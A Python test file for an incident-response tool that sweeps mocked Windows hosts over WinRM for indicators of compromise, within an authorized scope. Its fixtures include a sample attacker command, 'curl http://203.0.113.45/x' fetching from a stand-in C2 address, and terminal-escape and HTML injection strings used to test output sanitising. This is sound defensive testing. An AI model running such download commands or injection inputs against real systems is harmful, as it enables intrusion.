"""v2.16: the light check of many hosts, the scope and the loop, against stand-ins for Windows and WinRM.
Nothing here contacts a host: every connection that would be made is written down and compared with the scope."""

import hashlib
import json
import re
import shutil
import subprocess
from datetime import datetime, timezone
from pathlib import Path

import pytest
from typer.testing import CliRunner

from afa.cli import app
from afa.correlate import load_case
from afa.hostcheck import load
from afa.intel import classify, parse_intel
from afa.report import render_checks_terminal, render_sweep_html

PWSH = shutil.which("pwsh") or shutil.which("powershell")
needs_pwsh = pytest.mark.skipif(not PWSH, reason="PowerShell is not installed")
COLLECTOR, CHECK, LOOP = (Path("collector") / n for n in ("Invoke-AfaCollect.ps1", "AfaSweepCheck.ps1", "Invoke-AfaSweep.ps1"))
CASE = Path("examples/sample-case")
C2, SHA = "203.0.113.45", "AB" * 32


def pwsh(code, timeout=240):
    return subprocess.run([PWSH, "-NoProfile", "-NonInteractive", "-ExecutionPolicy", "Bypass", "-Command", code], capture_output=True, text=True, timeout=timeout)


# Six hosts. web-1 has the address in an open connection and in a process start, db-2 has a service with the file name,
# app-3 has the everyday twins of all of it, dc-4 has only the account, off-5 does not answer, old-6 answers without letting anything be read.
MOCK = r"""
$global:contacts = New-Object System.Collections.ArrayList
function global:New-PSSessionOption { param([switch]$NoMachineProfile, $OpenTimeout, $CancelTimeout) return 'option' }
function global:New-PSSession { throw 'a light check opens no lasting session' }
function global:Get-NetIPAddress { [pscustomobject]@{ IPAddress = '10.0.4.200' } }
function global:Invoke-Command { param($ComputerName, $ScriptBlock, $ArgumentList, $ThrottleLimit, [switch]$AsJob, $SessionOption, $Credential)
  $kids = foreach ($c in $ComputerName) {
    [void]$global:contacts.Add($c); $global:at = $c
    if ($c -eq 'off-5') { [pscustomobject]@{ Location = $c; State = 'Failed'; PSBeginTime = $null; out = @(); JobStateInfo = [pscustomobject]@{ Reason = [System.Exception]::new('WinRM cannot complete the operation') } } }
    else {
      $env:COMPUTERNAME = $c.ToUpper()
      $r = & $ScriptBlock @ArgumentList
      [pscustomobject]@{ Location = $c; State = 'Completed'; PSBeginTime = (Get-Date); out = @($r | ConvertTo-Json -Depth 8 | ConvertFrom-Json); JobStateInfo = [pscustomobject]@{ Reason = $null } }
    }
  }
  $env:COMPUTERNAME = 'OPS-WS'
  return [pscustomobject]@{ ChildJobs = @($kids) }
}
function global:Receive-Job { [CmdletBinding()] param($Job) $Job.out }
function global:Remove-Job { param($Job, [switch]$Force) }
function global:Stop-Job { param($Job) }
function global:Deny { [CmdletBinding()] param() if ($global:at -eq 'old-6') { Write-Error -Exception ([System.UnauthorizedAccessException]::new('Access is denied')) -ErrorAction $ErrorActionPreference; return $true } }
function global:Get-NetTCPConnection { [CmdletBinding()] param() if (Deny) { return }
  $far = @{ 'web-1' = '203.0.113.45'; 'app-3' = '203.0.113.4' }[$global:at]
  [pscustomobject]@{ LocalAddress = '10.0.4.11'; LocalPort = 5000; RemoteAddress = $(if ($far) { $far } else { '10.0.4.9' }); RemotePort = 443; State = 'Established'; OwningProcess = 7 } }
function global:Get-DnsClientCache { [CmdletBinding()] param() if (Deny) { return }
  [pscustomobject]@{ Entry = $(if ($global:at -eq 'app-3') { 'notc2.example' } else { 'www.example' }); Name = 'www.example'; Data = '192.0.2.1' } }
function global:Get-CimInstance { [CmdletBinding()] param($ClassName) if (Deny) { return }
  if ($ClassName -eq 'Win32_Process') { [pscustomobject]@{ ProcessId = 7; Name = 'app.exe'; ExecutablePath = 'C:\Apps\app.exe'; CommandLine = 'app.exe -k'; CreationDate = (Get-Date) } }
  if ($ClassName -eq 'Win32_Service') { [pscustomobject]@{ Name = 'Updater'; DisplayName = 'Updater'; PathName = $(if ($global:at -eq 'db-2') { '%SystemRoot%\Temp\UPD8.exe -s' } else { 'C:\Apps\upd8.exe.config' }); StartName = 'LocalSystem'; State = 'Running' } }
  if ($ClassName -eq 'Win32_ComputerSystem') { [pscustomobject]@{ Domain = 'corp.example' } } }
function global:Get-ScheduledTask { [CmdletBinding()] param() if (Deny) { return } }
function global:Get-ChildItem { [CmdletBinding()] param([Parameter(Position=0)]$Path, $LiteralPath) if (Deny) { return } }
function global:Get-ItemProperty { [CmdletBinding()] param($LiteralPath) if (Deny) { return }; throw [System.Management.Automation.ItemNotFoundException]::new('no such key') }
function global:New-Event($id, $data) {
  $e = [pscustomobject]@{ Id = $id; RecordId = 41; TimeCreated = [datetime]::UtcNow.AddHours(-1); Properties = @($data.Values | ForEach-Object { [pscustomobject]@{ Value = $_ } })
    _x = '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><EventData>' + (($data.Keys | ForEach-Object { "<Data Name=`"$_`">$([System.Security.SecurityElement]::Escape($data[$_]))</Data>" }) -join '') + '</EventData></Event>' }
  $e | Add-Member -MemberType ScriptMethod -Name ToXml -Value { $this._x } -PassThru }
function global:Get-WinEvent { [CmdletBinding()] param($ListLog, $FilterHashtable, $LogName, [switch]$Oldest, $MaxEvents)
  if (Deny) { return }
  if ($ListLog) { if ($ListLog -like '*Sysmon*') { $PSCmdlet.ThrowTerminatingError([System.Management.Automation.ErrorRecord]::new([System.Exception]::new('no such log'), 'NoMatchingLogsFound', 'ObjectNotFound', $null)) }; return [pscustomobject]@{ IsEnabled = $true } }
  if ($Oldest) { return [pscustomobject]@{ TimeCreated = [datetime]::UtcNow.AddDays(-2) } }
  switch ("$($global:at) $($FilterHashtable.Id)") {
    'web-1 4688' { New-Event 4688 ([ordered]@{ NewProcessName = 'C:\Windows\System32\curl.exe'; CommandLine = 'curl http://203.0.113.45/x'; TokenElevationType = '%%1936' }) }
    'db-2 4624' { New-Event 4624 ([ordered]@{ a = ''; b = ''; c = ''; d = ''; e = ''; TargetUserName = 'jdoe'; TargetDomainName = 'CORP'; IpAddress = '10.0.4.9' }) }
    'dc-4 4688' { New-Event 4688 ([ordered]@{ a = ''; SubjectUserName = 'x'; SubjectDomainName = 'CORP'; b = ''; c = ''; d = ''; e = ''; f = ''; g = ''; h = ''; TargetUserName = 'jdoe'; TargetDomainName = 'CORP' }) }
    'dc-4 4624' { foreach ($ip in '10.0.4.11', '10.0.4.200') { New-Event 4624 ([ordered]@{ TargetUserName = 'svc_backup'; TargetDomainName = 'CORP'; IpAddress = $ip }) } }
    'app-3 4624' { New-Event 4624 ([ordered]@{ TargetUserName = 'svc_backup2'; IpAddress = '10.0.4.9' }) }
    default { Write-Error -Message 'No events were found' -ErrorId 'NoMatchingEventsFound' -ErrorAction $ErrorActionPreference }
  } }
$cred = [pscredential]::new('CORP\svc_backup', (ConvertTo-SecureString 'not-a-real-password' -AsPlainText -Force))
"""
IOCS = f"# made up\n{C2}  # C2 # x\nfile=upd8.exe\nc2.example\nsvc_backup\nCORP\\jdoe\nC:\\Users\\Public\\u.exe\n\\\\files\\share\\u.exe\n{SHA}\n"


@pytest.fixture(scope="module")
def six(tmp_path_factory):
    d = tmp_path_factory.mktemp("six")
    (d / "iocs.txt").write_text(IOCS, encoding="utf-8")
    r = pwsh(f"{MOCK}; & ./{COLLECTOR} -Sweep '{d}/iocs.txt' -ComputerName web-1,db-2,app-3,dc-4,off-5,old-6,WEB-1 -Credential $cred -SweepSeconds 20 -CaseId T -Operator me -OutputPath '{d}/out'; 'contacts=' + ($global:contacts -join ',')")
    assert r.returncode == 0, r.stdout + r.stderr
    return d, r.stdout


@needs_pwsh
class TestTheLightCheck:
    def test_two_of_six_hold_it_one_is_not_reached_and_none_is_called_clean_for_silence(self, six):
        d, said = six
        r = load(d / "out" / "checks")
        by = {h["target"]: h for h in r["hosts"]}
        assert (r["asked"], r["hit"], r["clean"], r["no_answer"], r["rejected"]) == (6, 3, 1, 2, [])
        assert by["web-1"]["values"] == [C2] and {h["source"] for h in by["web-1"]["hits"]} == {"network connections", "process starts (4688)"}
        assert set(by["db-2"]["values"]) == {"upd8.exe", "CORP\\jdoe"} and any("UPD8.exe -s" in x["what"] for x in by["db-2"]["hits"])
        assert by["app-3"]["state"] == "clean" and not by["app-3"]["hits"]             # the everyday twin of every indicator
        assert by["dc-4"]["accounts_only"] and not by["web-1"]["accounts_only"]
        silent = {n["target"]: n["reason"] for n in r["not_reached"]}
        assert "WinRM cannot complete" in silent["off-5"] and "nothing on it could be read" in silent["old-6"]
        text = render_checks_terminal(r)
        assert "NOT REACHED  off-5" in text and "clean off-5" not in text and "clean old-6" not in text
        assert sorted(re.search(r"contacts=(.*)", said).group(1).split(",")) == ["app-3", "db-2", "dc-4", "off-5", "old-6", "web-1"]
        assert "at most" in said

    def test_the_operators_own_logon_is_set_aside_and_a_share_is_never_opened(self, six):
        r = load(six[0] / "out" / "checks")
        dc = next(h for h in r["hosts"] if h["target"] == "dc-4")
        assert [h["value"] for h in dc["hits"]] == ["CORP\\jdoe", "svc_backup"] and "10.0.4.11" in dc["hits"][1]["what"] and dc["own_logons_set_aside"] == "1"
        assert any("\\\\files\\share\\u.exe is not on a fixed drive" in g for g in dc["gaps"])

    def test_every_source_says_what_it_was(self, six):
        r = load(six[0] / "out" / "checks")
        app3 = next(h for h in r["hosts"] if h["target"] == "app-3")
        state = {s["source"]: s["state"] for s in app3["sources"]}
        assert state["name lookups (22, Sysmon)"] == "absent" and state["logons (4624)"] == "read" and state["running processes"] == "read"
        assert any(g.startswith("process starts (4688): read: none was recorded") for g in app3["gaps"])
        assert len(state) == 14

    def test_it_is_sealed_and_never_taken_for_a_collection(self, six, tmp_path):
        shutil.copytree(six[0] / "out" / "checks", tmp_path / "c")
        hosts, rejected = load_case(str(tmp_path / "c"))
        assert not hosts and len(rejected) == 4 and all("light check" in r["reason"] for r in rejected)
        f = next((tmp_path / "c").glob("SWEEP_app-3_*")) / "sweep.json"
        f.write_text(f.read_text(encoding="utf-8").replace("svc_backup", "svc_backuq"), encoding="utf-8")
        r = load(tmp_path / "c")
        assert "does not match the hash" in r["rejected"][0]["reason"]
        assert "app-3" in {n["target"] for n in r["not_reached"]} and "app-3" not in {h["target"] for h in r["hosts"]}

    def test_the_command_and_the_sweep_name_them(self, six, tmp_path):
        folder = str(six[0] / "out" / "checks")
        out = CliRunner().invoke(app, ["checks", folder, "--out", str(tmp_path / "c.json")])
        assert out.exit_code == 0 and "HIT   web-1" in out.output and json.loads((tmp_path / "c.json").read_text())["hit"] == 3
        out = CliRunner().invoke(app, ["sweep", "--packages", str(CASE), "--checks", folder, "--out", str(tmp_path / "s.html")])
        page = (tmp_path / "s.html").read_text(encoding="utf-8")
        assert out.exit_code == 0 and "NOT REACHED  off-5" in out.output and "not checked for" in out.output
        assert "Hosts that only got a light check" in page and "not reached" in page and "<script" not in page

    def test_a_stopped_run_leaves_no_host_clean(self, tmp_path):
        (tmp_path / "sweep-summary-1.json").write_text(json.dumps({"asked": ["a", "b"], "finished_at": "", "not_reached": []}))
        (tmp_path / "SWEEP_a_1").mkdir()
        r = load(tmp_path)
        assert [n["target"] for n in r["not_reached"]] == ["a", "b"] and not r["hosts"] and len(r["rejected"]) == 1


def answer(folder, host, at, back="", detail="", hits=(), days=7, counts=(), sources=None, written=""):
    d = folder / f"SWEEP_{host}_{at[:10]}{at[11:13]}"
    d.mkdir(parents=True)
    body = json.dumps({"host": {"computer": host}, "days": days, "finished_at": at, "sources": sources or [{"source": "logons (4624)", "state": "read", "count": 5, "back_to": back, "detail": detail}],
                       "hits": list(hits), "hit_counts": list(counts), "indicators": []})
    (d / "sweep.json").write_text(body)
    (d / "manifest.json").write_text(json.dumps({"kind": "light check", "target": host, "collected_at": written or at, "files": [{"name": "sweep.json", "sha256": hashlib.sha256(body.encode()).hexdigest()}]}))


class TestWhatStandsBesideClean:
    def test_a_log_that_begins_late_and_a_detail_are_gaps(self, tmp_path):
        answer(tmp_path, "a", "2026-05-08T00:00:00Z", back="2026-05-07T21:00:00Z")
        answer(tmp_path, "b", "2026-05-08T00:00:00Z", back="2026-05-01T00:00:00Z")
        answer(tmp_path, "c", "2026-05-08T00:00:00Z", detail="80 process(es) do not show their file")
        gaps = {h["target"]: h["gaps"] for h in load(tmp_path)["hosts"]}
        assert "back to 2026-05-07T21:00:00Z" in gaps["a"][0] and gaps["b"] == [] and "80 process" in gaps["c"][0]

    def test_a_later_silence_is_said(self, tmp_path):
        answer(tmp_path, "a", "2026-05-08T00:00:00Z")
        (tmp_path / "sweep-summary-1.json").write_text(json.dumps({"asked": ["a"], "finished_at": "2026-05-08T01:00:00Z", "not_reached": [{"target": "a", "reason": "timed out"}]}))
        assert "asked again later and not reached (timed out)" in load(tmp_path)["hosts"][0]["gaps"][0]
        answer(tmp_path, "b", "2030-05-08T00:00:00Z", written="2026-05-08T00:00:00Z")                # a host's own clock settles nothing
        (tmp_path / "sweep-summary-2.json").write_text(json.dumps({"asked": ["a", "b"], "started_at": "2026-05-08T02:00:00Z", "finished_at": ""}))
        assert all("asked again later" in h["gaps"][0] for h in load(tmp_path)["hosts"])
        answer(tmp_path, "b", "2026-05-08T03:00:00Z")                                                # and one that answered since has no gap
        assert next(h for h in load(tmp_path)["hosts"] if h["target"] == "b")["gaps"] == []

    def test_a_check_cut_off_in_the_logs_keeps_its_hit(self, tmp_path):
        answer(tmp_path, "a", "2026-05-08T00:00:00Z", hits=[{"value": C2, "type": "ipv4", "source": "network connections", "row": {"remote": C2}}], counts=[{"source": "network connections", "value": C2, "count": 90}],
               sources=[{"source": "network connections", "state": "read"}, {"source": "event logs", "state": "failed", "detail": "not read to the end"}])
        h = load(tmp_path)["hosts"][0]
        assert h["state"] == "hit" and any(g.startswith("event logs: failed") for g in h["gaps"]) and any("first 1 of 90 rows" in g for g in h["gaps"])

    def test_broken_input_never_stops_it(self, tmp_path):
        for i, bad in enumerate((b"[]", b"{", b"\xff\xfe", b'{"kind": "light check", "files": 3}', b"[" * 5000)):
            (tmp_path / f"SWEEP_{i}").mkdir()
            (tmp_path / f"SWEEP_{i}" / "manifest.json").write_bytes(bad)
            (tmp_path / f"SWEEP_{i}" / "sweep.json").write_bytes(b"{}")
            (tmp_path / f"sweep-summary-{i}.json").write_bytes(bad)
        r = load(tmp_path)
        assert not r["hosts"] and len(r["rejected"]) >= 9

    def test_text_from_a_host_cannot_steer_the_terminal(self, tmp_path):
        answer(tmp_path, "a", "2026-05-08T00:00:00Z", hits=[{"value": "\x1b]0;x\x07", "source": "\x1b[31m", "ts": "\ud800", "row": {"\x1b": "\x1b[2J\nHIT  b"}}])
        text = render_checks_terminal(load(tmp_path))
        assert "\x1b" not in text and "\x07" not in text and "\nHIT  b" not in text and text.encode("utf-8")


def test_hostile_rows_stay_text():
    host = {"target": "x\x1b[31m", "computer": "x", "state": "hit", "hits": [{"value": "<script>", "source": "s", "ts": "", "what": "a\nHIT  fake <b>"}], "gaps": [], "values": []}
    light = {"asked": 1, "hit": 1, "clean": 0, "no_answer": 0, "hosts": [host], "not_reached": [{"target": "<i>", "reason": "<u>"}], "rejected": [], "limits": []}
    text, page = render_checks_terminal(light), render_sweep_html({"light": light})
    assert "\x1b" not in text and "\nHIT  fake" not in text and "<script>" not in page and "<b>fake" not in page and "<i>" not in page and "<u>" not in page


@needs_pwsh
def test_the_scope_and_the_matching():
    r = pwsh("& ./tests/sweep_functions.ps1; exit $LASTEXITCODE")
    assert r.returncode == 0 and "FAIL" not in r.stdout and r.stdout.count("ok ") > 25, r.stdout + r.stderr


@needs_pwsh
def test_the_collector_reads_a_list_as_the_analyzer_does(tmp_path):
    lines = [IOCS, "HKLM\\Software\\x", "hash: " + "CD" * 32, "https://c2.example/a#b # label", "a@b.example", "2001:db8::1", "version.dll", "a.b", "host=box", "user: Bob", "weird (x)", "\"C:\\a b\\c.exe\"", "/tmp/x", "a b.exe",
             "EF" * 20, "01" * 16, "192.0.2.4.5", "-x.example", "SVC_BACKUP", "ip = 192.0.2.4", "x.unknown1", "conhost.exe", "a:b"]
    (tmp_path / "l.txt").write_text("\n".join(lines), encoding="utf-8")
    r = pwsh(f"$a=[System.Management.Automation.Language.Parser]::ParseFile((Resolve-Path '{COLLECTOR}'),[ref]$null,[ref]$null); foreach($f in $a.EndBlock.Statements | ? {{ $_.Name -in 'Get-IndicatorType','Read-Indicators' }}) {{ . ([scriptblock]::Create($f.Extent.Text)) }};"
             f"Read-Indicators ([System.IO.File]::ReadAllLines('{tmp_path}/l.txt')) | % {{ \"$($_.type)|$($_.value)\" }}")
    assert r.stdout.splitlines() == [f"{i['type']}|{i['value']}" for i in parse_intel(str(tmp_path / "l.txt"))], r.stderr
    assert classify("version.dll") == "filename"


# The loop, with a stand-in for the collector that answers from the sample case and writes down every host it is given.
FAKE = r"""
param([string[]]$ComputerName, [string]$Sweep, [int]$SweepSeconds, [int]$Days, [string]$OutputPath, [string]$CaseId, [string]$Operator, [int]$ThrottleLimit, $Credential, [int]$MaxEvents, [int]$HostTimeoutSeconds, [int]$FileScanSeconds, [int]$JournalSeconds, [int]$LiveMemorySeconds, [switch]$NoEventLogFiles, [string]$StopFile)
Add-Content -Path "$env:FAKE_LOG" -Value "$(if ($Sweep) { 'check' } elseif ($NoEventLogFiles) { 'light' } elseif ($PSBoundParameters.ContainsKey('JournalSeconds')) { if ($LiveMemorySeconds) { throw 'memory was asked for' }; "again $Days" } else { "collect$MaxEvents" }) $($ComputerName -join ',')"
if ($env:FAKE_DAYS -and -not $Sweep -and -not $NoEventLogFiles -and -not $PSBoundParameters.ContainsKey('JournalSeconds')) { Add-Content -Path "$env:FAKE_DAYS" -Value "$Days $($ComputerName -join ',')" }
if ($PSBoundParameters.ContainsKey('JournalSeconds') -and -not $NoEventLogFiles -and -not $Sweep) { foreach ($c in $ComputerName) { $n = @(Get-ChildItem -LiteralPath $OutputPath -Directory -Filter "$c-*" -ErrorAction SilentlyContinue).Count; $from = "$env:FAKE_CASE/$c-again$(if ($n -and (Test-Path "$env:FAKE_CASE/$c-again$n")) { $n })"; if (Test-Path $from) { Copy-Item -Recurse $from "$OutputPath/$c-$([guid]::NewGuid().ToString('N'))" } }; return }
if ($env:FAKE_STOP -and $StopFile -and -not $Sweep) { Set-Content -LiteralPath $StopFile -Value '' }
if ($NoEventLogFiles) { foreach ($c in $ComputerName) { if (Test-Path "$env:FAKE_FLEET/$c") { Copy-Item -Recurse "$env:FAKE_FLEET/$c" "$OutputPath/$c" } }; return }
if (-not $Sweep) { foreach ($c in $ComputerName) { if (Test-Path "$env:FAKE_CASE/$c") { Copy-Item -Recurse "$env:FAKE_CASE/$c" "$OutputPath/$c" } }; return }
$values = @(Get-Content $Sweep)
$no = @()
foreach ($c in $ComputerName) {
  if ($c -like 'off-*') { $no += @{ target = $c; reason = 'no answer' }; continue }
  $dir = New-Item -ItemType Directory -Force -Path "$OutputPath/checks/SWEEP_$($c)_$([guid]::NewGuid().ToString('N'))"
  $hits = @(if ($env:FAKE_HITS -and ($env:FAKE_HITS -split ',') -contains $c) { @{ value = '203.0.113.45'; type = 'ipv4'; source = 'network connections'; row = @{ remote = 'x' } } })
  if ($env:FAKE_COMMON -and $c -like $env:FAKE_COMMON) { $hits += @{ value = 'C:\Windows\Temp\setup.exe'; type = 'path'; source = 'named paths'; row = @{ path = 'C:\Windows\Temp\setup.exe' } } }
  $j = ConvertTo-Json -Depth 6 @{ host = @{ computer = $c.ToUpper() }; finished_at = '2026-05-03T00:00:00Z'; sources = @(@{ source = 'network connections'; state = 'read'; count = 1 }); hits = $hits; indicators = @() }
  [System.IO.File]::WriteAllText("$dir/sweep.json", $j)
  ConvertTo-Json -Depth 6 @{ kind = 'light check'; target = $c; files = @(@{ name = 'sweep.json'; sha256 = (Get-FileHash "$dir/sweep.json").Hash }) } | Set-Content "$dir/manifest.json"
}
New-Item -ItemType Directory -Force -Path "$OutputPath/checks" | Out-Null
ConvertTo-Json -Depth 6 @{ asked = $ComputerName; not_reached = $no; finished_at = 'x' } | Set-Content "$OutputPath/checks/sweep-summary-$([guid]::NewGuid().ToString('N')).json"
"""


# a name service of our own: the addresses of each name. This workstation is 10.0.0.9
DNS = """$global:dns = ConvertFrom-Json '@@'
function global:Resolve-DnsName { param($Name, $Type, [switch]$DnsOnly, [switch]$NoHostsFile, [switch]$QuickTimeout, $ErrorAction) if ($Type -eq 'A') { foreach ($a in @($global:dns.$Name)) { if ($a) { @{ IPAddress = $a } } } } }
function global:Get-NetIPAddress { param($ErrorAction) @{ IPAddress = '10.0.0.9' } }
"""


def deeper(folder) -> Path:
    """The sample case, and beside each of its hosts what a second collection brings that asks for 365 days: the host's own log begins
    on 2026-04-18, and from there every kind of record was read whole. The stand-in gives it when a host is collected once more.
    That is the domain controller, which was read seven days back. web-01, the first host, was read 365 days back already."""
    from test_joined import again
    c = Path(folder) / "sample-case"
    if not c.exists():
        shutil.copytree(CASE, c)
        for h in ("web-01", "db-02", "dc-01"):
            again(CASE / h, c / f"{h}-again", "2026-05-04T00:00:00Z", _whole)
    return c


def _whole(f):
    """A collection that asked for 365 days: every kind of record whole from where the host's own log begins (2026-04-18)."""
    f["coverage.json"].update(window_days=365, window_start="2025-05-04T00:00:00Z", max_events=1000000)
    for r in f["coverage.json"]["events"]:
        r.update(window_start="2025-05-04T00:00:00Z", complete=True, complete_since="", kept=r["read"], first_of_combination=0, repeats_not_kept=0, repeats=[], oldest_read="2026-04-18T02:00:00Z")


_DEEPER = []


def loop(tmp_path, args, start=("web-01",), hits="", timeout=300, only_next=False, broken=False, stop=False, case=None, common="", put=None, name="", dns=None, python=""):
    import os
    import sys
    import tempfile
    if case is None:        # the domain controller of the sample case is collected once more: seven days are too few before the attack there
        if not _DEEPER:
            _DEEPER.append(deeper(tempfile.mkdtemp(prefix="afa-deeper-")))
        case = _DEEPER[0]
    pk = tmp_path / "packages"
    pk.mkdir()
    for h in start:
        shutil.copytree(CASE / h, pk / h)
    if put:
        shutil.copytree(put, pk / put.name)
    if only_next:       # without web-01's own try at dc-01, only db-02's records lead there
        f, m = pk / "web-01/events.json", pk / "web-01/manifest.json"
        f.write_text(json.dumps([e for e in json.loads(f.read_text(encoding="utf-8")) if "dc-01" not in json.dumps(e).lower()]), encoding="utf-8")
        d = json.loads(m.read_text(encoding="utf-8"))
        next(x for x in d["files"] if x["name"] == "events.json")["sha256"] = hashlib.sha256(f.read_bytes()).hexdigest().upper()
        m.write_text(json.dumps(d), encoding="utf-8")
    (tmp_path / "fake.ps1").write_text(FAKE.replace("if (-not $Sweep) {", "throw 'made to fail'; if (-not $Sweep) {") if broken else FAKE, encoding="utf-8")
    py = sys.executable
    if python:                      # stands before the real one, which is called with `-m afa.cli ...`
        (tmp_path / "py.py").write_text(python, encoding="utf-8")
        py = str(tmp_path / "py.ps1")
        Path(py).write_text(f"& '{sys.executable}' '{tmp_path}/py.py' @args\nexit $LASTEXITCODE\n", encoding="utf-8")
    env = {**os.environ, "FAKE_LOG": str(tmp_path / "log"), "FAKE_DAYS": str(tmp_path / "days"), "FAKE_CASE": str(Path(case).resolve()), "FAKE_HITS": hits, "FAKE_FLEET": str((CASE.parent / "sample-fleet").resolve()), "FAKE_STOP": "1" if stop else "", "FAKE_COMMON": common, **({"COMPUTERNAME": name} if name else {})}
    r = subprocess.run([PWSH, "-NoProfile", "-NonInteractive", "-ExecutionPolicy", "Bypass", "-Command",
                        f"{DNS.replace('@@', json.dumps(dns)) if dns else ''}& ./{LOOP} -Packages '{pk}' -OutputPath '{tmp_path}/run' -Collector '{tmp_path}/fake.ps1' -Python '{py}' -CaseId T {args}"],
                       capture_output=True, text=True, timeout=timeout, env=env)
    log = (tmp_path / "log").read_text().split("\n")[:-1] if (tmp_path / "log").exists() else []
    run = json.loads((tmp_path / "run" / "sweep-run.json").read_text()) if (tmp_path / "run" / "sweep-run.json").exists() else {}
    return r, log, run


@needs_pwsh
class TestTheLoop:
    def test_from_one_host_it_finds_the_path_by_itself_and_stops(self, tmp_path):
        r, log, run = loop(tmp_path, "-Scope web-01,db-02,dc-01 -TargetsOnly -CollectWith @{ MaxEvents = 9 }", only_next=True)
        assert r.returncode == 0, r.stdout + r.stderr
        # the domain controller is read once more, as far back as a collection goes: seven days are too few before the attack there.
        # web-01 was read 365 days back already, to where its own log begins
        assert log == ["check db-02", "collect9 db-02", "check dc-01", "collect9 dc-01", "again 365 dc-01"]
        assert [x["added"] for x in run["rounds"]] == [["db-02"], ["dc-01"], [], []] and "names no further host" in run["stopped"]
        assert [(f["host"], f["came"]) for f in run["further"]] == [("dc-01", True)] and not run["not_again"]
        assert {o["host"]: o["reason"] for o in run["out_of_scope"]} == {"fs-03": "outside the authorized scope"} and run["still_named"] == ["fs-03"]
        first = json.loads((tmp_path / "run/round-01/collect.json").read_text())
        assert first["collect"][0]["host"] == "db-02" and "named by WEB-01" in first["collect"][0]["reason"]
        assert (tmp_path / "run/sweep.html").exists() and (tmp_path / "run/campaign.html").exists()

    def test_the_whole_scope_is_checked_and_nothing_outside_it(self, tmp_path):
        r, log, run = loop(tmp_path, "-Scope web-01,db-02,app-7,off-9,hmi-1 -Exclude 'hmi-*'", hits="app-7")
        assert r.returncode == 0, r.stdout + r.stderr
        assert log[:2] == ["check db-02,app-7,off-9", "collect0 app-7,db-02"]            # a hit on an indicator goes before a named host
        contacted = {h for x in log for h in x.split(" ")[-1].split(",")}
        assert contacted == {"db-02", "app-7", "off-9"}                                  # never dc-01, which the evidence names, nor hmi-1
        assert sum("off-9" in x for x in log) == 1                                       # a silent host is asked once
        assert run["could_not_collect"][0]["host"] == "app-7"                            # the stand-in has no package for it
        assert {o["host"] for o in run["out_of_scope"]} == {"dc-01"}
        assert "NOT REACHED  off-9" in r.stdout

    def test_it_stops_at_its_limits_and_names_what_is_left(self, tmp_path):
        r, log, run = loop(tmp_path, "-Scope web-01,db-02,dc-01,app-7 -MaxHosts 1", hits="app-7,db-02")
        assert r.returncode == 0, r.stdout + r.stderr
        assert log == ["check db-02,dc-01,app-7", "collect0 app-7"] and "added no host" in run["stopped"]
        assert [x["host"] for x in run["left"]] == ["db-02", "dc-01"] and "limit of 1" in run["left"][0]["reason"]

    def test_max_hosts_and_max_rounds(self, tmp_path):
        r, log, run = loop(tmp_path, "-Scope web-01,db-02,dc-01 -TargetsOnly -MaxRounds 1", only_next=True)
        assert log == ["check db-02", "collect0 db-02"] and "1 round" in run["stopped"] and run["still_named"] == ["dc-01"], r.stdout + r.stderr

    def test_without_a_yes_nothing_is_contacted(self, tmp_path):
        r, log, run = loop(tmp_path, "-Scope web-01,db-02 -ConfirmEachRound")
        assert log == [] and run["stopped"] == "the operator stopped it" and (tmp_path / "run/round-01/check.json").exists(), r.stdout + r.stderr

    def test_a_collector_that_stops_does_not_end_the_run_in_silence(self, tmp_path):
        r, log, run = loop(tmp_path, "-Scope web-01,db-02 -TargetsOnly", broken=True)
        assert r.returncode == 0 and any("made to fail" in t for t in run["trouble"]) and run["finished_at"] and run["could_not_collect"][0]["host"] == "db-02", r.stdout + r.stderr

    def test_without_a_scope_it_does_not_start(self, tmp_path):
        r, log, run = loop(tmp_path, "-TargetsOnly")
        assert r.returncode != 0 and "set the authorized scope first" in r.stderr + r.stdout and not log and not run

    def test_from_intel_alone(self, tmp_path):
        (tmp_path / "i.txt").write_text(f"{C2}\n")
        r, log, run = loop(tmp_path, f"-Scope db-02,app-7 -Iocs '{tmp_path}/i.txt'", start=(), hits="db-02")
        assert r.returncode == 0 and log[:2] == ["check db-02,app-7", "collect0 db-02"], r.stdout + r.stderr


@needs_pwsh
class TestAnInvestigationOnItsOwn:
    """v3.3, items 1 to 3: one machine and a scope, and the rest happens by itself."""

    def test_from_one_name_to_the_whole_path(self, tmp_path):
        r, log, run = loop(tmp_path, "-StartWith web-01 -Scope web-01,db-02,dc-01,hmi-1 -Exclude 'hmi-*'", start=())
        assert r.returncode == 0, r.stdout + r.stderr
        assert log[0] == "collect0 web-01" and run["first"] == {"asked": ["web-01"], "got": ["web-01"]}
        assert {h for x in log for h in x.split(" ")[-1].split(",")} == {"web-01", "db-02", "dc-01"}
        # one package for each host, and one more of the domain controller, read as far back as a collection goes
        assert sorted(p.name[:6] for p in (tmp_path / "packages").iterdir()) == ["db-02", "dc-01", "dc-01-", "web-01"] and run["now"]["step"] == "done"
        assert [(f["host"], f["days"], f["came"]) for f in run["further"]] == [("dc-01", 365, True)] and not run["not_again"]
        said = {q["id"]: q for q in json.loads((tmp_path / "run/complete.json").read_text(encoding="utf-8"))["questions"]}
        # the first record on patient zero is not called the beginning: its own log holds 14 days before it, and 30 are looked for
        assert said["beginning"]["state"] == "unsure" and "WEB-01" in said["beginning"]["because"][0] and "14 days of complete log coverage" in said["beginning"]["because"][0]
        assert "own log begins there" in said["beginning"]["next"][0] and said["reach"]["state"] == "yes"
        assert said["searched"]["state"] == "yes" and said["answered"]["state"] == "yes"
        assert said["named"]["state"] == "no" and "outside the authorized scope" in " ".join(said["named"]["because"])       # fs-03: named, and not in the scope

    def test_the_first_host_is_read_as_far_back_as_a_collection_goes(self, tmp_path):
        """The day something was noticed is only the latest day it can have begun, and the beginning is looked for on the first host."""
        r, log, run = loop(tmp_path, "-StartWith web-01 -Scope web-01,db-02,dc-01 -Days 30", start=())
        assert (tmp_path / "days").read_text().split("\n")[:2] == ["365 web-01", "30 db-02,dc-01"], r.stdout + r.stderr

    def test_the_first_hosts_days_can_be_set_and_chosen_hosts_keep_their_own(self, tmp_path):
        for n, (args, want) in enumerate((("-StartWith web-01 -Scope web-01 -Days 30 -FirstDays 90", "90 web-01"), ("-StartWith web-01 -Scope web-01 -Days 200 -FirstDays 90", "200 web-01"),
                                          ("-StartWith web-01,db-02 -Scope web-01,db-02 -Days 30 -OnlyCollect", "30 web-01,db-02"))):
            t = tmp_path / str(n)
            t.mkdir()
            r, log, run = loop(t, args, start=())
            assert (t / "days").read_text().split("\n")[0] == want, r.stdout + r.stderr

